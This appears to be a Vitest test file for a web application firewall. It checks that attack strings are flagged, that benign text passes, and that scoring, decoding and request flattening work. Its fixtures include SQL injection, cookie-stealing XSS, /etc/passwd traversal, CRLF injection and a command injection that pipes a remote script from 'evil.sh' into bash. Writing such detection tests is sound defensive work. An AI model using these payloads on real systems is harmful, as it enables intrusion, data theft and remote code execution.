import { describe, expect, it } from "vitest";
import { createWaf, normalize, scanString } from "../src/engine.js";
import { extractInspections, inspectRequest } from "../src/middleware.js";

const waf = createWaf();

describe("engine — malicious payloads are caught", () => {
  const cases: Array<[string, string]> = [
    ["union select", "' UNION SELECT username, password FROM users --"],
    ["stacked drop", "id=1; DROP TABLE users"],
    ["script tag", "<script>alert(document.cookie)</script>"],
    ["event handler", "<img src=x onerror=alert(1)>"],
    ["javascript uri", "javascript:alert(1)"],
    ["path traversal", "../../../../etc/passwd"],
    ["encoded traversal", "..%2f..%2f..%2fetc%2fpasswd"],
    ["command injection", "file=; curl evil.sh | bash"],
    ["php wrapper", "data://text/plain;base64,AAAA"],
    ["crlf", "x%0d%0aSet-Cookie: pwned=1"],
  ];
  for (const [name, payload] of cases) {
    it(name, () => {
      const r = waf.inspectOne("query", "q", payload);
      expect(r.hits.length).toBeGreaterThan(0);
      expect(r.anomalyScore).toBeGreaterThan(0);
    });
  }
});

describe("engine — benign input passes", () => {
  const benign = [
    "hello world",
    "my email is a@b.com",
    "I selected the second option",
    "2 + 2 = 4",
    "path/to/normal/file.txt",
    "a sentence with a -- dash",
    '{"note": "please include the budget"}',
  ];
  for (const v of benign) {
    it(JSON.stringify(v), () => {
      const r = waf.inspectOne("query", "q", v);
      expect(r.blocked).toBe(false);
    });
  }
});

describe("scoring / threshold", () => {
  it("single high hit blocks in enforce mode", () => {
    const r = waf.inspectOne("query", "q", "' union select 1,2");
    expect(r.blocked).toBe(true);
    expect(r.anomalyScore).toBeGreaterThanOrEqual(20);
  });
  it("monitor mode never blocks", () => {
    const monitor = createWaf({ mode: "monitor" });
    const r = monitor.inspectOne("query", "q", "<script>alert(1)</script>");
    expect(r.hits.length).toBeGreaterThan(0);
    expect(r.blocked).toBe(false);
  });
  it("exempt fields are skipped", () => {
    const w = createWaf({ exemptFields: ["password"] });
    const r = w.inspectOne("body", "password", "P@ss<word>123");
    expect(r.hits.length).toBe(0);
  });
});

describe("normalize", () => {
  it("decodes double-encoding", () => {
    expect(normalize("%253Cscript%253E")).toContain("<script>");
  });
  it("does not throw on bad encoding", () => {
    expect(() => normalize("%E0%A4%A")).not.toThrow();
  });
});

describe("request extraction", () => {
  it("flattens query/body/headers", () => {
    const inspections = extractInspections({
      url: "/search?q=test",
      query: { q: "test", nested: { a: "b" } },
      body: { list: ["x", "y"] },
      headers: { "user-agent": "bot" },
    });
    const fields = inspections.map((i) => `${i.part}:${i.field}`);
    expect(fields).toContain("query:q");
    expect(fields).toContain("query:nested.a");
    expect(fields).toContain("body:list[1]");
    expect(fields).toContain("header:user-agent");
  });

  it("blocks an inspectRequest with an attack in the body", () => {
    const r = inspectRequest({ method: "POST", body: { comment: "<script>x</script>" } });
    expect(r.blocked).toBe(true);
  });
});
